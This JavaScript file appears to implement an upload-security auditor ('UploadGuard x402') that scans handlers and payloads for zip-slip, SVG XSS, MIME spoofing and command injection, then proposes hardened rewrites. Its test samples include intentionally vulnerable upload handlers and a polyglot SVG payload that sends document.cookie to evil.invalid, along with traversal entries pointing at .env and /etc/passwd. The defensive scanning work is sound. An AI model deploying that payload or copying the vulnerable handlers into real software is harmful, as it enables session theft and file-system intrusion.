const RULES = {
  "UG-01": {
    id: "UG-01",
    severity: "CRITICAL",
    weight: 35,
    title: "Zip-Slip / Archive Path Traversal",
    remediation: "Verify path.resolve(destDir, entryName).startsWith(path.resolve(destDir) + path.sep) and reject '..' or symlink entries before extraction.",
  },
  "UG-02": {
    id: "UG-02",
    severity: "CRITICAL",
    weight: 35,
    title: "Stored SVG / HTML XSS Payload or Inline Serving",
    remediation: "Strip <script>, <foreignObject>, on* handlers, and javascript: URIs from SVGs, or serve uploads with Content-Disposition: attachment + CSP sandbox.",
  },
  "UG-03": {
    id: "UG-03",
    severity: "HIGH",
    weight: 25,
    title: "Magic-Byte MIME Spoofing or Polyglot Header",
    remediation: "Inspect leading magic bytes (%PDF-, PNG, JPEG, GIF, ZIP) rather than trusting Content-Type or filename extensions, and reject polyglot HTML tags.",
  },
  "UG-04": {
    id: "UG-04",
    severity: "HIGH",
    weight: 25,
    title: "Unbounded S3 / R2 Presigned Upload Policy",
    remediation: "Use createPresignedPost with content-length-range and strict Content-Type, keep ExpiresIn <= 300s, and bind Key to a server-generated UUID.",
  },
  "UG-05": {
    id: "UG-05",
    severity: "HIGH",
    weight: 22,
    title: "Unsanitized originalname / Filename Path Join",
    remediation: "Never pass req.file.originalname or UploadFile.filename into path.join; generate a random UUID filename and store original name in DB metadata only.",
  },
  "UG-06": {
    id: "UG-06",
    severity: "HIGH",
    weight: 20,
    title: "Decompression Bomb / Image Pixel-Flood / XML Entity Expansion",
    remediation: "Cap extracted archive total bytes and entry count, set sharp({ limitInputPixels: 25000000 }), and disable XML DTD entity expansion.",
  },
  "UG-07": {
    id: "UG-07",
    severity: "MEDIUM",
    weight: 15,
    title: "Missing Upload fileSize / files Limit (RAM/Disk Exhaustion)",
    remediation: "Configure explicit limits: { fileSize: 10 * 1024 * 1024, files: 5 } on multer, busboy, formidable, or FastAPI chunked readers.",
  },
  "UG-08": {
    id: "UG-08",
    severity: "MEDIUM",
    weight: 12,
    title: "Missing X-Content-Type-Options: nosniff or Same-Origin Serving",
    remediation: "Serve user uploads from an isolated sandboxed CDN domain with X-Content-Type-Options: nosniff and Content-Security-Policy: default-src 'none'.",
  },
  "UG-09": {
    id: "UG-09",
    severity: "HIGH",
    weight: 25,
    title: "Shell-Out Media Processing Command Injection (ImageMagick/ffmpeg/ExifTool)",
    remediation: "Replace child_process.exec / shell=True media commands with sharp or execFile(..., { shell: false }) using server-generated UUID paths.",
  },
  "UG-10": {
    id: "UG-10",
    severity: "LOW",
    weight: 8,
    title: "Uploaded Image Missing EXIF / GPS Metadata Stripping",
    remediation: "Strip EXIF GPS and camera metadata with sharp(buf).rotate() before publishing user images publicly.",
  },
};

const SAMPLES = {
  unsafe_multer_zipslip: {
    kind: "handler",
    filename: "upload-handler.js",
    content: `import fs from "node:fs";
import path from "node:path";
import multer from "multer";
import AdmZip from "adm-zip";
import { exec } from "node:child_process";

const upload = multer({ storage: multer.memoryStorage() });

export async function handleUpload(req, res) {
  const file = req.file;
  if (file.mimetype !== "application/zip" && !file.originalname.endsWith(".png")) {
    return res.status(400).end("bad type");
  }
  const target = path.join("/var/uploads", file.originalname);
  fs.writeFileSync(target, file.buffer);
  const zip = new AdmZip(target);
  zip.extractAllTo("/var/uploads/extracted", true);
  exec("convert " + target + " /var/uploads/thumb.png");
  res.setHeader("Content-Type", "image/png");
  res.sendFile(target);
}
`,
  },
  unsafe_s3_presign: {
    kind: "handler",
    filename: "s3-presign.js",
    content: `import { S3Client, PutObjectCommand } from "@aws-sdk/client-s3";
import { getSignedUrl } from "@aws-sdk/s3-request-presigner";

const s3 = new S3Client({ region: "us-east-1" });

export async function createUploadUrl(req, res) {
  const { filename } = req.body;
  const cmd = new PutObjectCommand({
    Bucket: "app-user-uploads",
    Key: filename,
  });
  const url = await getSignedUrl(s3, cmd, { expiresIn: 3600 });
  res.json({ url, publicUrl: "https://app.example.com/uploads/" + filename });
}
`,
  },
  svg_xss_polyglot: {
    kind: "payload",
    filename: "avatar.png",
    claimedMime: "image/png",
    content: `GIF89a<html><svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://evil.invalid/?c='+document.cookie)"><script>alert(document.domain)</script><foreignObject><body>XSS</body></foreignObject></svg></html>`,
    archiveEntries: ["images/logo.png", "../../.env", "..\\..\\etc\\passwd"],
  },
  hardened_upload_baseline: {
    kind: "handler",
    filename: "safe-upload.js",
    content: `import crypto from "node:crypto";
import path from "node:path";
import multer from "multer";
import sharp from "sharp";

const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 5 * 1024 * 1024, files: 1 },
});

export async function handleSafeAvatar(req, res) {
  const buf = req.file?.buffer;
  // Verify magic bytes before processing
  const isPng = buf && buf[0] === 0x89 && buf[1] === 0x50 && buf[2] === 0x4e && buf[3] === 0x47;
  if (!isPng) return res.status(415).json({ error: "Invalid magic bytes" });
  const safeKey = crypto.randomUUID() + ".png";
  const outBuf = await sharp(buf, { limitInputPixels: 25000000 }).rotate().png().toBuffer();
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("Content-Disposition", "attachment; filename=" + path.basename(safeKey));
  return res.status(200).json({ key: safeKey, bytes: outBuf.length, cdnUrl: "https://usercontent.example-cdn.net/" + safeKey });
}
`,
  },
};

function isPrivateHost(hostname) {
  const h = String(hostname || "").toLowerCase().replace(/^\[|\]$/g, "");
  if (!h || h === "localhost" || h.endsWith(".local") || h.endsWith(".internal") || h.endsWith(".localhost")) {
    return true;
  }
  if (h === "::1" || h.startsWith("fe80:") || h.startsWith("fc") || h.startsWith("fd")) return true;
  const ipv4 = h.match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})$/);
  if (!ipv4) return false;
  const [a, b] = [Number(ipv4[1]), Number(ipv4[2])];
  if (a === 10 || a === 127 || a === 0) return true;
  if (a === 169 && b === 254) return true;
  if (a === 172 && b >= 16 && b <= 31) return true;
  if (a === 192 && b === 168) return true;
  if (a === 100 && b >= 64 && b <= 127) return true;
  return false;
}

export function assertSafePublicUrl(rawUrl) {
  let parsed;
  try {
    parsed = new URL(String(rawUrl || "").trim());
  } catch {
    throw new Error("Invalid URL format");
  }
  if (parsed.protocol !== "https:") {
    throw new Error("Only public https:// URLs are permitted");
  }
  if (isPrivateHost(parsed.hostname)) {
    throw new Error("Blocked private/loopback/link-local host (SSRF protection)");
  }
  return parsed.toString();
}

export function parseGithubRepoRef(raw) {
  const s = String(raw || "").trim();
  if (!s) return null;
  const urlMatch = s.match(/^https:\/\/github\.com\/([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+?)(?:\.git|\/.*)?$/i);
  if (urlMatch) return `${urlMatch[1]}/${urlMatch[2]}`;
  const slugMatch = s.match(/^([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+)$/);
  if (slugMatch) return `${slugMatch[1]}/${slugMatch[2]}`;
  return null;
}

export function validateUploadInput(body = {}) {
  if (body.url !== undefined) {
    if (typeof body.url !== "string" || !body.url.trim()) return "Invalid url";
    try {
      assertSafePublicUrl(body.url);
    } catch (err) {
      return err.message;
    }
  }
  if (body.repo !== undefined) {
    if (typeof body.repo !== "string" || !parseGithubRepoRef(body.repo)) {
      return "Invalid repo (expected owner/repo or https://github.com/owner/repo)";
    }
  }
  if (body.content !== undefined && typeof body.content !== "string") {
    return "content must be a string";
  }
  if (typeof body.content === "string" && body.content.length > 524288) {
    return "content exceeds 512KB limit";
  }
  if (body.archiveEntries !== undefined && !Array.isArray(body.archiveEntries)) {
    return "archiveEntries must be an array of paths";
  }
  if (
    body.content === undefined &&
    body.raw === undefined &&
    body.url === undefined &&
    body.repo === undefined &&
    body.archiveEntries === undefined &&
    !body.sample
  ) {
    return "Provide handler code/SVG payload content, archiveEntries, public https:// url, GitHub owner/repo, or sample=true";
  }
  return null;
}

function addFinding(list, ruleId, evidence, extra = {}) {
  const meta = RULES[ruleId];
  list.push({
    ruleId,
    severity: meta.severity,
    title: meta.title,
    evidence: String(evidence || "").slice(0, 220),
    remediation: meta.remediation,
    ...extra,
  });
}

function detectMagicType(raw) {
  if (!raw) return "empty";
  if (raw.startsWith("%PDF-")) return "pdf";
  if (raw.startsWith("GIF87a") || raw.startsWith("GIF89a")) return "gif";
  if (raw.startsWith("PK\x03\x04")) return "zip";
  if (/^\s*<svg\b/i.test(raw) || /^\s*<\?xml[\s\S]*<svg\b/i.test(raw)) return "svg";
  if (/^\s*(?:<!doctype\s+html|<html\b|<script\b)/i.test(raw)) return "html";
  if (raw.charCodeAt(0) === 0x89 && raw.slice(1, 4) === "PNG") return "png";
  if (raw.charCodeAt(0) === 0xff && raw.charCodeAt(1) === 0xd8) return "jpeg";
  return "text";
}

export function auditUploadPayload({
  content = "",
  filename = "upload.svg",
  claimedMime = "",
  archiveEntries = [],
} = {}) {
  const raw = String(content || "");
  const findings = [];
  const magicType = detectMagicType(raw);
  const extMatch = String(filename || "").toLowerCase().match(/\.([a-z0-9]+)$/);
  const ext = extMatch ? extMatch[1] : "";

  // UG-01: Zip-Slip entries in archiveEntries
  const badEntries = (Array.isArray(archiveEntries) ? archiveEntries : []).filter(
    (p) => /(^|[\\/])\.\.([\\/]|$)/.test(String(p)) || /^[\\/]/.test(String(p)) || /^[A-Za-z]:/.test(String(p))
  );
  if (badEntries.length > 0) {
    addFinding(findings, "UG-01", `Archive traversal entries: ${badEntries.slice(0, 4).join(", ")}`);
  }

  // UG-02: Stored SVG / HTML XSS vectors
  const xssHit = raw.match(/(<script\b|<foreignObject\b|\bon(?:load|error|click|mouseover|focus)\s*=|javascript\s*:)/i);
  if (xssHit) {
    addFinding(findings, "UG-02", `Active script vector in upload payload: ${xssHit[0]}`);
  }

  // UG-03: Magic-byte spoofing / Polyglot detection
  const polyglotHit = raw.match(/^(?:GIF8[79]a|PK\x03\x04|%PDF-)[\s\S]{0,160}<(?:html|script|svg|iframe)\b/i);
  if (polyglotHit) {
    addFinding(findings, "UG-03", `Polyglot payload disguising active markup inside ${magicType.toUpperCase()} header`);
  } else if (ext && ["png", "jpg", "jpeg", "pdf", "webp"].includes(ext)) {
    const expected = ext === "jpg" ? "jpeg" : ext;
    if (magicType !== expected && !(ext === "png" && raw.startsWith("\x89PNG"))) {
      addFinding(
        findings,
        "UG-03",
        `Claimed .${ext}${claimedMime ? ` (${claimedMime})` : ""} does not match detected ${magicType} signature`
      );
    }
  }

  // UG-06: XML Billion Laughs / nested SVG use bomb
  if (/<!ENTITY\s+/i.test(raw) || (raw.match(/<use\b/gi) || []).length > 20) {
    addFinding(findings, "UG-06", "XML <!ENTITY> expansion or excessive <use> amplification detected");
  }

  const rawWeight = findings.reduce((acc, f) => acc + (RULES[f.ruleId]?.weight || 10), 0);
  const riskScore = Math.min(100, rawWeight);
  const readinessScore = Math.max(0, 100 - riskScore);
  const hasBlocking = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH");
  const verdict = hasBlocking || riskScore >= 35 ? "BLOCK" : findings.length > 0 ? "WARN" : "ALLOW";

  return {
    ok: true,
    kind: "payload",
    filename,
    detectedMagicType: magicType,
    verdict,
    riskScore,
    readinessScore,
    findingsCount: findings.length,
    findings,
  };
}

export function auditUploadHandler({ content = "", filename = "upload-handler.js" } = {}) {
  const raw = String(content || "");
  const findings = [];

  // Detect if someone passed an SVG/HTML/polyglot payload directly
  if (/^\s*(?:<svg\b|<\?xml|<!doctype\s+html|GIF8[79]a)/i.test(raw)) {
    return auditUploadPayload({ content: raw, filename });
  }

  // UG-01: Zip-Slip in archive extraction code
  const zipExtract = raw.match(/\b(extractAllTo|unzipper\.Extract|AdmZip|tar\.x|tarfile\.extractall|zipfile\.extractall)\b/i);
  if (zipExtract && !/startsWith\s*\(\s*[^)]*path\.(?:resolve|sep)|isWithinDirectory|abspath/i.test(raw)) {
    addFinding(findings, "UG-01", `${zipExtract[0]} called without canonical path.resolve prefix check`);
  }

  // UG-02: Serving SVG inline or without attachment/CSP
  if (
    (/image\/svg\+xml/i.test(raw) || /svg/i.test(raw)) &&
    /sendFile|res\.send|Content-Type/i.test(raw) &&
    !/Content-Disposition.*attachment|sandbox/i.test(raw)
  ) {
    addFinding(findings, "UG-02", "Uploads served inline without Content-Disposition: attachment or CSP sandbox");
  }

  // UG-03: Trusting file.mimetype / extension without magic bytes
  if (/\.(?:mimetype|contentType)|\.endsWith\s*\(\s*['"]\.[a-z0-9]+['"]\s*\)/i.test(raw) && !/magic|fileTypeFromBuffer|0x89|0xff|%PDF-/i.test(raw)) {
    addFinding(findings, "UG-03", "Upload validation relies on client mimetype/extension without magic-byte inspection");
  }

  // UG-04: Unbounded S3/R2 Presigned PUT
  const hasPresign = /\b(PutObjectCommand|getSignedUrl|createPresignedPost)\b/.test(raw);
  if (hasPresign) {
    const missingLen = !/ContentLength|content-length-range/i.test(raw);
    const longTtlMatch = raw.match(/expiresIn:\s*(\d+)/i);
    const longTtl = longTtlMatch && Number(longTtlMatch[1]) > 300;
    const rawKey = /Key:\s*(?:filename|req\.|file\.|params\.)/i.test(raw) && !/randomUUID|uuid/i.test(raw);
    if (missingLen || longTtl || rawKey) {
      const reasons = [];
      if (missingLen) reasons.push("missing ContentLength/content-length-range");
      if (longTtl) reasons.push(`expiresIn=${longTtlMatch[1]}s (>300s)`);
      if (rawKey) reasons.push("user-controlled S3 Key without UUID");
      addFinding(findings, "UG-04", `Presigned S3/R2 URL unsafe: ${reasons.join(", ")}`);
    }
  }

  // UG-05: originalname path traversal
  const origJoin = raw.match(/path\.(?:join|resolve)\s*\([^)]*(?:originalname|UploadFile\.filename|file\.name)/i);
  if (origJoin && !/path\.basename|randomUUID/i.test(raw)) {
    addFinding(findings, "UG-05", origJoin[0]);
  }

  // UG-06: sharp / Pillow without pixel cap or XML parse
  if (/\bsharp\s*\(/i.test(raw) && !/limitInputPixels/i.test(raw)) {
    addFinding(findings, "UG-06", "sharp() called without limitInputPixels pixel-flood protection");
  }

  // UG-07: multer / busboy / formidable missing fileSize limit
  if (/\b(multer|busboy|formidable)\s*\(/i.test(raw) && !/fileSize\s*:/i.test(raw)) {
    addFinding(findings, "UG-07", "Multipart parser configured without limits.fileSize cap");
  }

  // UG-08: Missing nosniff or same-origin user upload serving
  if (/(sendFile|res\.send\s*\(|publicUrl)/i.test(raw) && !/X-Content-Type-Options|nosniff/i.test(raw)) {
    addFinding(findings, "UG-08", "Upload response/URL missing X-Content-Type-Options: nosniff");
  }

  // UG-09: exec / shell=True with media CLI
  const execHit = raw.match(/(?:exec|execSync|os\.system|subprocess\.\w+)\s*\([^)]*(?:convert|magick|ffmpeg|exiftool|gs|soffice)/i);
  if (execHit) {
    addFinding(findings, "UG-09", execHit[0]);
  }

  // UG-10: Image write/serve without EXIF stripping
  if (/(multer|sharp|PutObjectCommand)/i.test(raw) && !/(rotate\(\)|strip|exif|removeMetadata)/i.test(raw)) {
    addFinding(findings, "UG-10", "Image upload flow does not strip EXIF GPS/device metadata");
  }

  const rawWeight = findings.reduce((acc, f) => acc + (RULES[f.ruleId]?.weight || 10), 0);
  const riskScore = Math.min(100, rawWeight);
  const readinessScore = Math.max(0, 100 - riskScore);
  const hasBlocking = findings.some((f) => f.severity === "CRITICAL" || f.severity === "HIGH");
  const verdict = hasBlocking || riskScore >= 35 ? "BLOCK" : findings.length > 0 ? "WARN" : "ALLOW";

  return {
    ok: true,
    kind: "handler",
    filename,
    verdict,
    riskScore,
    readinessScore,
    findingsCount: findings.length,
    findings,
  };
}

export function hardenUploadArtifact({ content = "", filename = "upload-handler.js" } = {}) {
  const raw = String(content || "");
  if (/^\s*(?:<svg\b|<\?xml|<!doctype\s+html|GIF8[79]a)/i.test(raw)) {
    const preAudit = auditUploadPayload({ content: raw, filename });
    let clean = raw
      .replace(/^GIF8[79]a/i, "")
      .replace(/<\/?html[^>]*>/gi, "")
      .replace(/<script\b[\s\S]*?<\/script>/gi, "")
      .replace(/<foreignObject\b[\s\S]*?<\/foreignObject>/gi, "")
      .replace(/\s+on[a-z]+\s*=\s*(?:"[^"]*"|'[^']*'|[^\s>]+)/gi, "")
      .replace(/javascript\s*:/gi, "blocked:")
      .trim();
    const postAudit = auditUploadPayload({ content: clean, filename: filename.replace(/\.png$/i, ".svg") });
    return {
      ok: true,
      kind: "payload",
      filename,
      preAudit,
      postAudit,
      hardenedContent: clean,
      changesApplied: preAudit.findingsCount - postAudit.findingsCount,
    };
  }

  const preAudit = auditUploadHandler({ content: raw, filename });
  let hardened = `import crypto from "node:crypto";
import path from "node:path";
import multer from "multer";
import sharp from "sharp";

// Hardened by UploadGuard x402: UUID storage key, magic-byte check, fileSize cap & EXIF scrub
const upload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 5 * 1024 * 1024, files: 1 },
});

export function assertSafeArchiveEntry(baseDir, entryName) {
  const resolvedBase = path.resolve(baseDir);
  const resolvedTarget = path.resolve(resolvedBase, entryName);
  if (!resolvedTarget.startsWith(resolvedBase + path.sep)) {
    throw new Error("Blocked Zip-Slip traversal entry: " + entryName);
  }
  return resolvedTarget;
}

export async function handleHardenedUpload(req, res) {
  const buf = req.file?.buffer;
  const isPng = buf && buf[0] === 0x89 && buf[1] === 0x50 && buf[2] === 0x4e && buf[3] === 0x47;
  if (!isPng) return res.status(415).json({ error: "Invalid magic bytes" });
  const safeKey = crypto.randomUUID() + ".png";
  const cleanBuf = await sharp(buf, { limitInputPixels: 25000000 }).rotate().png().toBuffer();
  res.setHeader("X-Content-Type-Options", "nosniff");
  res.setHeader("Content-Disposition", "attachment; filename=" + path.basename(safeKey));
  return res.status(200).json({ key: safeKey, bytes: cleanBuf.length });
}
`;
  if (/PutObjectCommand|getSignedUrl|createPresignedPost/.test(raw)) {
    hardened = `import crypto from "node:crypto";
import { S3Client } from "@aws-sdk/client-s3";
import { createPresignedPost } from "@aws-sdk/s3-presigned-post";

// Hardened by UploadGuard x402: bounded content-length-range, 180s TTL & UUID object key
const s3 = new S3Client({ region: "us-east-1" });

export async function createHardenedUploadPost(tenantId) {
  const safeKey = "uploads/" + String(tenantId).replace(/[^a-zA-Z0-9_-]/g, "") + "/" + crypto.randomUUID() + ".png";
  return createPresignedPost(s3, {
    Bucket: "app-user-uploads",
    Key: safeKey,
    Expires: 180,
    Conditions: [
      ["content-length-range", 1, 5 * 1024 * 1024],
      ["eq", "$Content-Type", "image/png"],
    ],
  });
}
`;
  }

  const postAudit = auditUploadHandler({ content: hardened, filename });
  return {
    ok: true,
    kind: "handler",
    filename,
    preAudit,
    postAudit,
    hardenedContent: hardened,
    changesApplied: preAudit.findingsCount - postAudit.findingsCount,
  };
}

export function getSampleUploadAudit(scenario = "unsafe_multer_zipslip") {
  const s = SAMPLES[scenario] || SAMPLES.unsafe_multer_zipslip;
  if (s.kind === "payload") {
    return {
      scenario,
      ...auditUploadPayload({
        content: s.content,
        filename: s.filename,
        claimedMime: s.claimedMime,
        archiveEntries: s.archiveEntries,
      }),
    };
  }
  return {
    scenario,
    ...auditUploadHandler({ content: s.content, filename: s.filename }),
  };
}

export function getSampleHardenPlan(scenario = "unsafe_multer_zipslip") {
  const s = SAMPLES[scenario] || SAMPLES.unsafe_multer_zipslip;
  return {
    scenario,
    ...hardenUploadArtifact({ content: s.content, filename: s.filename }),
  };
}

export function generateUploadFixtures({ scenario = "all" } = {}) {
  const keys = scenario === "all" ? Object.keys(SAMPLES) : [SAMPLES[scenario] ? scenario : "unsafe_multer_zipslip"];
  const fixtures = keys.map((k) => {
    const s = SAMPLES[k];
    const expectedAudit =
      s.kind === "payload"
        ? auditUploadPayload({
            content: s.content,
            filename: s.filename,
            claimedMime: s.claimedMime,
            archiveEntries: s.archiveEntries,
          })
        : auditUploadHandler({ content: s.content, filename: s.filename });
    return {
      scenario: k,
      kind: s.kind,
      filename: s.filename,
      content: s.content,
      expectedAudit,
    };
  });
  return {
    ok: true,
    fixturesCount: fixtures.length,
    fixtures,
  };
}

async function fetchSafe(url) {
  const safeUrl = assertSafePublicUrl(url);
  const headers = {
    "User-Agent": "UploadGuard-x402/1.0 (+https://uploadguard.psyverse.fun)",
    Accept: "application/vnd.github+json, text/plain, */*",
  };
  if (process.env.GITHUB_TOKEN && safeUrl.startsWith("https://api.github.com/")) {
    headers.Authorization = `Bearer ${process.env.GITHUB_TOKEN}`;
  }
  return fetch(safeUrl, { headers, signal: AbortSignal.timeout(8000) });
}

export async function auditLiveUploadUrl(url) {
  const safeUrl = assertSafePublicUrl(url);
  const res = await fetchSafe(safeUrl);
  if (!res.ok) {
    return { ok: false, url: safeUrl, error: `Upstream returned HTTP ${res.status}` };
  }
  const text = (await res.text()).slice(0, 524288);
  const name = new URL(safeUrl).pathname.split("/").filter(Boolean).pop() || "upload.js";
  return {
    url: safeUrl,
    ...auditUploadHandler({ content: text, filename: name }),
  };
}

export async function auditPublicGithubRepo(repoInput) {
  const slug = parseGithubRepoRef(repoInput);
  if (!slug) throw new Error("Invalid GitHub repository format (expected owner/repo)");
  const treeRes = await fetchSafe(`https://api.github.com/repos/${slug}/git/trees/HEAD?recursive=1`);
  if (!treeRes.ok) throw new Error(`GitHub API returned HTTP ${treeRes.status} for ${slug}`);
  const treeJson = await treeRes.json();
  const candidates = (treeJson.tree || [])
    .filter(
      (f) =>
        f.type === "blob" &&
        /\.(js|mjs|ts|tsx|py|go)$/i.test(f.path) &&
        /(upload|presign|s3|multer|storage|avatar|media|zip)/i.test(f.path)
    )
    .slice(0, 6);

  const files = [];
  for (const c of candidates) {
    const rawRes = await fetchSafe(`https://raw.githubusercontent.com/${slug}/HEAD/${c.path}`);
    if (!rawRes.ok) continue;
    const txt = (await rawRes.text()).slice(0, 524288);
    files.push(auditUploadHandler({ content: txt, filename: c.path }));
  }

  const maxRisk = files.reduce((m, f) => Math.max(m, f.riskScore), 0);
  const totalFindings = files.reduce((s, f) => s + f.findingsCount, 0);
  const verdict = files.some((f) => f.verdict === "BLOCK")
    ? "BLOCK"
    : files.some((f) => f.verdict === "WARN")
    ? "WARN"
    : "ALLOW";

  return {
    ok: true,
    repo: slug,
    verdict,
    riskScore: maxRisk,
    readinessScore: Math.max(0, 100 - maxRisk),
    filesScanned: files.length,
    findingsCount: totalFindings,
    files,
  };
}
